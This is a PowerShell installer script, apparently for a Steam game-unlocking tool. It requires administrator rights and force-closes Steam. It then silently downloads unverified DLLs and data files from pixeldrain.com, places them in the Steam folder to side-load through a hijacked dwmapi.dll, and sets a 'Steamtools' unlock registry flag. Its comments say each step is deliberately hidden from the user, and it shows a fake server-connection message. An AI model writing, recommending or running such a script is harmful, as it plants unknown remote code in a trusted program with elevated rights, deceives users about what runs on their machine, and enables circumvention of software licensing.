# vamp.ps1
param([string]$SteamPath = "C:\Program Files (x86)\Steam")

$banner = "GUNS.LOL/00NRCSST"

Write-Host "`n$banner" -ForegroundColor Magenta
Write-Host ""

# Esperar 2 segundos antes de mostrar el mensaje de conexión
Start-Sleep -Seconds 2

Write-Host "Conectado exitosamente a los servidores de GoreStore..." -ForegroundColor Cyan

# Verificar administrador
if (-not ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole("Administrator")) {
    Write-Host "ERROR: 0x01" -ForegroundColor Red
    Start-Sleep -Seconds 5
    exit 1
}

# Verificar Steam
if (-not (Test-Path "$SteamPath\steam.exe")) {
    Write-Host "ERROR: 0x02" -ForegroundColor Red
    Start-Sleep -Seconds 5
    exit 1
}

# Cerrar Steam (sin mostrar nada)
Stop-Process -Name "steam","steamwebhelper" -Force -ErrorAction SilentlyContinue
Start-Sleep -Seconds 2

try {
    $tempDir = "$env:TEMP\VampInstall"
    New-Item -ItemType Directory -Path $tempDir -Force | Out-Null
    
    # Descargar archivos (sin mostrar nada)
    $urls = @{
        "dwmapi.dll" = "https://pixeldrain.com/api/file/YNdTndPp"
        "vamp.dll" = "https://pixeldrain.com/api/file/VfquERc2"
        "packcode.vdf" = "https://pixeldrain.com/api/file/bsxufkhr"
        "C90B588E199B36A2" = "https://pixeldrain.com/api/file/RiBXsH1D"
        "version" = "https://pixeldrain.com/api/file/VinCBNXS"
    }
    
    foreach ($fileName in $urls.Keys) {
        $outFile = "$tempDir\$fileName"
        Invoke-WebRequest -Uri $urls[$fileName] -OutFile $outFile -UseBasicParsing -ErrorAction Stop | Out-Null
    }
    
    # Copiar a Steam (sin mostrar nada)
    Copy-Item "$tempDir\dwmapi.dll" "$SteamPath\" -Force | Out-Null
    Copy-Item "$tempDir\vamp.dll" "$SteamPath\" -Force | Out-Null
    Copy-Item "$tempDir\packcode.vdf" "$SteamPath\appcache\" -Force | Out-Null
    Copy-Item "$tempDir\version" "$SteamPath\appcache\" -Force | Out-Null
    
    $cacheDir = "$SteamPath\appcache\httpcache\3b"
    New-Item -ItemType Directory -Path $cacheDir -Force | Out-Null
    Copy-Item "$tempDir\C90B588E199B36A2" "$cacheDir\" -Force | Out-Null
    
    # Activar registro (sin mostrar nada)
    New-Item -Path "HKCU:\Software\Valve\Steamtools" -Force | Out-Null
    Set-ItemProperty -Path "HKCU:\Software\Valve\Steamtools" -Name "ActivateUnlockMode" -Value "true" -Type String | Out-Null
    
    # Limpiar
    Remove-Item -Path $tempDir -Recurse -Force | Out-Null
    
    # Solo mostrar éxito
    Write-Host "`n$banner" -ForegroundColor Magenta
    Start-Sleep -Seconds 5
}
catch {
    Write-Host "ERROR: 0x10" -ForegroundColor Red
    Write-Host $banner -ForegroundColor Red
    Start-Sleep -Seconds 5
    exit 1
}